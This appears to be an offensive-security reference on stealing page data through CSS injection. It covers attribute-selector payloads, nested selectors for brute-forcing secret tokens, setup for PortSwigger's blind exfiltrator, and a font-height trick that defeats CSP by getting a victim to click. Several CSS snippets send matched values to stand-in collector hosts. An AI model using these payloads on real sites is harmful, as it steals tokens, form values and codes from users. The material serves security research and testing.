# Exfiltration with a full `<style>` element

Everything here needs a `<style>` element, an `@import`ed sheet, or any other
position where you can write selectors. For a `style` attribute only, use
`inline-style-exfiltration.md`.

## The request trigger: a variable with a fallback

A matched selector has to *cause* a request. Assign the URL to a custom
property, then consume that property with a fallback of `none`:

```css
input[value="1337"] { --value: url(/collect?value=1337); }
input { background: var(--value, none); }
```

The fallback is not cosmetic. Without it, an undefined variable makes the whole
`background` declaration invalid, and every other request assigned to that
property dies with it. With it, unmatched selectors resolve to `none` and the
matched ones still fire.

## Attribute selectors read attribute values

`[attr^="a"]` starts-with, `[attr$="a"]` ends-with, `[attr*="a"]` contains,
`[attr="a"]` exact. These are the only read primitive CSS gives you, and they
work on any attribute of any element — `value`, `href`, `name`, `action`,
`data-*`, `title`.

## `:has()` removes the need to know the structure

The sibling combinator (`input[value="x"] + div`) requires you to know what
element follows. `:has()` does not:

```css
div:has(input[value="1337"]) { background: url(/collect?value=1337); }
```

Read `:has()` as "return the element on the left if anything beneath it matches
the argument". It also solves hidden inputs, which cannot paint a background of
their own — you style an ancestor instead.

## Target `html`, because nothing else styles it

Once a property is assigned, a later assignment of equal or greater specificity
overwrites it, so one request per property is all the cascade allows. Setting
the background on `body` risks the page's own styles clobbering it. No real
application sets a background on the `html` element, so `html:has(...)` is the
reliable carrier for a blind run.

## `:not()` cycles through same-type elements

Cycling the alphabet against `input[name^="x"]` matches *some* input every time,
and the cascade keeps only one. Once a value is enumerated, exclude that element
and the enumerator moves to the next one:

```css
html:has(input[name^="m"]):not(input[name="mytoken"]) { background: url(/m); }
```

`nth-of-type()` looks like the answer and is not: it requires the same-type
elements to be siblings, which form fields in wrapper divs never are.

## Unlimited requests: many backgrounds, one property

`background` accepts a comma-separated list. Initialise a large number of
variables, each defaulting to `none`, and assign all of them to `html`'s
background at once. Every variable that a selector defined becomes a real
request; the rest collapse to `none`. This is what makes a blind run possible
when you do not know how many elements you will find.

## `@import` chaining for volume

Serve CSS from a collector that holds the response open until it is ready to
move on, with each chunk importing the next. The server controls pacing, so a
run can walk character positions in sequence rather than shipping one enormous
stylesheet. Pepe Vila's and d0nut's posts are the origin of this pattern; the
blind exfiltrator adapted it from a known-count counter to a timer, because a
blind run does not know how many elements exist.

Operational notes for the PortSwigger exfiltrator
(`github.com/portswigger/blind-css-exfiltration`): `node
css-exfiltrator-server.js`, default `localhost:5001`, started by
`@import 'http://HOST:5001/start'`. Serve it behind an HTTP/2 host — mixed
protocols trigger preflights. An Apache `ProxyPass /path http://localhost:5001`
in front works. It recovers input names and values, textarea names, form
actions and anchor hrefs, over nearly the whole printable ASCII range; it
excludes NUL and newlines, which you can add back if the target plausibly
carries them. One run takes on the order of a minute, and the demo instance is
one session per IP — host your own.

## Nested selectors shrink a token brute force

A 12-character hex token is too much CSS to enumerate flat. Nesting emits the
expensive anchoring selector once and hangs cheap variants off it:

```css
a[href^="https://target/callback?token="] {
  &[href*="en=00000"] { --s: url(//COLLECTOR/s/00000); }
  &[href*="a1781&o"] { --e: url(//COLLECTOR/e/a1781); }
}
```

Matching the parameter-name prefix (`en=`) and the following delimiter (`&o`)
anchors five characters at each end precisely. Beyond five characters per end
the CSS becomes impractical.

For the middle: also emit plain `[href*="XXXXX"]` probes for five-character
chunks *anywhere* in the URL. Server-side you then know the first five, the last
five, and a set of floating chunks; slice one character off the known start and
one off the known end and match the floating chunks against those slices to
recover the remaining positions. This works for almost any 12-character hex
token that has no repeated four-character substring. `:not()` prunes chunks
whose context shows they came from elsewhere in the URL
(`&[href*="e96de"]:not([href*="_e96de"])`).

Where the injection is a clipboard paste into a rich-text editor rather than a
stored field, Firefox is the browser to target: it keeps inline `<style>` and
allows background requests, while Chrome rewrites style blocks into attributes
and Safari drops them. Firefox blocks `@import` and animations there, so you
are limited to attribute selectors and brute force.

## When CSP blocks every external resource

Numeric codes in text nodes (the kind a user is asked to copy into a site) are
still reachable without any outbound request, trading a victim click for the
data.

1. **Pre-generate links.** Emit an `<a>` for every *unordered* digit-frequency
   combination, encoding it in the fragment: `//COLLECTOR#0x1&1x1&2x2&9x2`. You
   cannot enumerate permutations, but you can enumerate "which digits, how many
   of each".
2. **Build a font-height oracle.** One `@font-face` per digit, scoped by
   `unicode-range`, with `descent-override: 200%`, so selecting that font
   inflates only that digit:

   ```css
   @font-face { font-family: has_0; src: local('Courier New');
                unicode-range: U+0030; descent-override: 200%; }
   ```
3. **Cycle the fonts with `@keyframes`**, setting a `--flag` alongside each
   font and inserting a neutral frame (`font-family: arial`) between digits so
   measurements settle.
4. **Count occurrences** from the height delta:
   `--c: calc(round((var(--h) - BASE) / STEP))`, then use `if()` on `--flag`
   and `--c` to run exactly the one paused `forwards` animation that identifies
   this digit at this frequency. Each such animation drives its variable to
   `0%`.
5. **Reveal the right link with `inset`.** Give every link
   `inset: max(var(--zero1,100%), var(--one1,100%), …)`. `100%` parks a link
   off-screen bottom-right; `0%` makes it full-screen. `max()` returns `0%`
   only when every contributing variable was set, so exactly the matching link
   covers the viewport. The victim clicks anywhere and the fragment carries the
   answer.

Temani Afif's height work and Paul Gerste's font exfiltration are the
foundations here.
